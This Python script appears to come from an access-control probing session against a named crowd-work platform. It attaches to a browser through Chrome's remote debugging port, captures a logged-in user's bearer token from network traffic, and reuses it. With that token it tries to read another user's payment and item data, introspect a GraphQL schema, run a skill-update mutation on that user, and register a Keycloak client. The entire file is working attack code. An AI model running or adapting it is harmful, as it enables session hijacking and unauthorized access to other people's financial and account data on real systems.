"""Hunt round: broker payments cross-user read, tasks collection filter,
items other-user narrow filter, bulk skill bogus-skill error ordering,
Keycloak dynamic registration POST attempt. Passive token only."""
import json, time, urllib.request, urllib.error, urllib.parse, sys, base64
sys.stdout.reconfigure(encoding='utf-8')
import websocket

BASE = "http://127.0.0.1:9222"

def get(url, timeout=15):
    return urllib.request.urlopen(url, timeout=timeout).read()

targets = json.loads(get(BASE + "/json/list"))
mine = [t for t in targets if t.get("type") == "page" and "starshot.scilliance.com" in (t.get("url") or "")]
assert mine, "no tab"
socks = []
for t in mine:
    s = websocket.create_connection(t["webSocketDebuggerUrl"], timeout=10)
    s.settimeout(0.3)
    s.send(json.dumps({"id": 1, "method": "Network.enable", "params": {}}))
    socks.append(s)
tok = ""

def listen_token(seconds):
    global tok
    tok = ""
    end = time.time() + seconds
    while time.time() < end and not tok:
        for s in socks:
            try: raw = s.recv()
            except websocket.WebSocketTimeoutException: continue
            except Exception: continue
            try: m = json.loads(raw)
            except Exception: continue
            if m.get("method") != "Network.requestWillBeSent": continue
            req = (m.get("params") or {}).get("request") or {}
            for k, v in (req.get("headers") or {}).items():
                if k.lower() == "authorization" and v.lower().startswith("bearer "):
                    tok = v[7:]
            if tok: break
    return tok

print("passive listen...", flush=True)
assert listen_token(180), "no token"
for s in socks:
    try: s.close()
    except Exception: pass

def b64d(s):
    s += "=" * (-len(s) % 4)
    return json.loads(base64.urlsafe_b64decode(s))
claims = b64d(tok.split(".")[1])
sub = claims.get("sub")
print("sub:", sub, "exp-in:", claims.get("exp", 0) - int(time.time()), "s", flush=True)
OTHER = "00185492-894c-4588-b1fa-dd6c72952397"
today = time.strftime("%Y-%m-%d", time.gmtime())
yday = time.strftime("%Y-%m-%d", time.gmtime(time.time() - 86400))

def http(method, url, body=None, form=False, timeout=30):
    data = body
    r = urllib.request.Request(url, data=data, method=method)
    if data is not None:
        r.add_header("Content-Type", "application/x-www-form-urlencoded" if form else "application/json")
    r.add_header("Authorization", "Bearer " + tok)
    try:
        with urllib.request.urlopen(r, timeout=timeout) as resp:
            return resp.status, resp.read().decode('utf-8', 'replace')
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode('utf-8', 'replace')
    except Exception as e:
        return -1, repr(e)[:200]

# 1. broker payments query: OTHER user
body = json.dumps({"users": [{"providerId": "idmsac", "userId": OTHER}],
                   "startTime": today + "T00:00:00Z", "endTime": today + "T23:59:59Z"}).encode()
st, t = http("POST", "https://starshot.scilliance.com/payments/query/user-daily-summary", body)
print(f"\nPAYMENTS QUERY other-user -> {st} : {t[:500]}", flush=True)
body2 = json.dumps({"users": [{"providerId": "idmsac", "userId": OTHER}, {"providerId": "idmsac", "userId": sub}],
                    "startTime": today + "T00:00:00Z", "endTime": today + "T23:59:59Z"}).encode()
st, t = http("POST", "https://starshot.scilliance.com/payments/query/user-daily-summary", body2)
print(f"PAYMENTS QUERY other+self -> {st} : {t[:500]}", flush=True)

GQL = "https://task-viewer-service.scilliance.com/v0/graphql"

def gql(opname, query, variables=None, timeout=30):
    b = json.dumps({"operationName": opname, "query": query, "variables": variables or {}}).encode()
    return http("POST", GQL, b, timeout=timeout)

def show(label, st, t, n=800):
    print(f"\n{label} -> {st} : {t[:n]}", flush=True)
    return t

def base_type_str(to):
    while to and to.get("kind") in ("NON_NULL", "LIST"):
        to = to.get("ofType") or {}
    return (to or {}).get("name")

def type_fields(tname):
    q = 'query F { __type(name: "%s") { fields { name type { name kind ofType { name kind } } } } }' % tname
    st, t = gql("F", q)
    out = []
    try:
        for f in (json.loads(t)["data"]["__type"] or {}).get("fields") or []:
            out.append((f["name"], base_type_str(f["type"])))
    except Exception:
        print(f"type_fields {tname} err {t[:200]}", flush=True)
    return out

# 2. MetricTask fields + tasks by brokerCollectionId
mt = type_fields("MetricTask")
print("MetricTask fields:", mt, flush=True)
scalars = [n for n, b in mt if b in ("String", "Int", "Float", "Boolean", "ID")]
sel = " ".join(scalars[:10]) or "__typename"
show("tasks(brokerCollectionId)", *gql("Dyn",
    "query Dyn($filter: TaskFilter!, $limit: Int) { tasks(filter: $filter, limit: $limit) { totalCount nodes { " + sel + " } } }",
    {"filter": {"brokerCollectionId": "6240f921-1e76-4739-9160-027033cfe8a5"}, "limit": 2}), 1200)

# 3. items other-user narrow
mi = type_fields("MetricItemsResponse")
print("MetricItemsResponse fields:", mi, flush=True)
show("items(userIds=[OTHER], 2d range)", *gql("Dyn",
    "query Dyn($filter: ItemFilter!, $limit: Int) { items(filter: $filter, limit: $limit) { __typename } }",
    {"filter": {"userIds": [OTHER], "dateRange": [yday + "T00:00:00Z", today + "T23:59:59Z"]}, "limit": 2}, timeout=70), 700)

# 4. bulk skill: other user, bogus skill (error ordering, no change possible)
q_bulk = ('mutation bulkSkillUpdate { aamUsersSkillBatchUpdate(body: {reason: "authz-probe", '
          'users: ["%s"], skillRemovals: [], skillUpdates: ["0"]}) { modifiedUsers errors { error userRef } } }' % OTHER)
show("bulkSkillUpdate(OTHER, bogus skill 0)", *gql("bulkSkillUpdate", q_bulk), 700)

# 5. Keycloak dynamic registration attempt (single POST, minimal public client)
reg = {"clientId": "authz-probe-client", "protocol": "openid-connect",
       "redirectUris": ["https://starshot.scilliance.com/"], "publicClient": True}
st, t = http("POST", "https://auth.scilliance.com/auth/realms/tag-crowd/clients-registrations/openid-connect",
             json.dumps(reg).encode(), timeout=20)
print(f"\nKEYCLOAK REGISTRATION POST -> {st} : {t[:400]}", flush=True)
if st in (200, 201):
    try:
        d = json.loads(t)
        print("registered clientId:", d.get("clientId"), "secret present:", bool(d.get("secret")), flush=True)
    except Exception:
        pass
print("\nDONE")
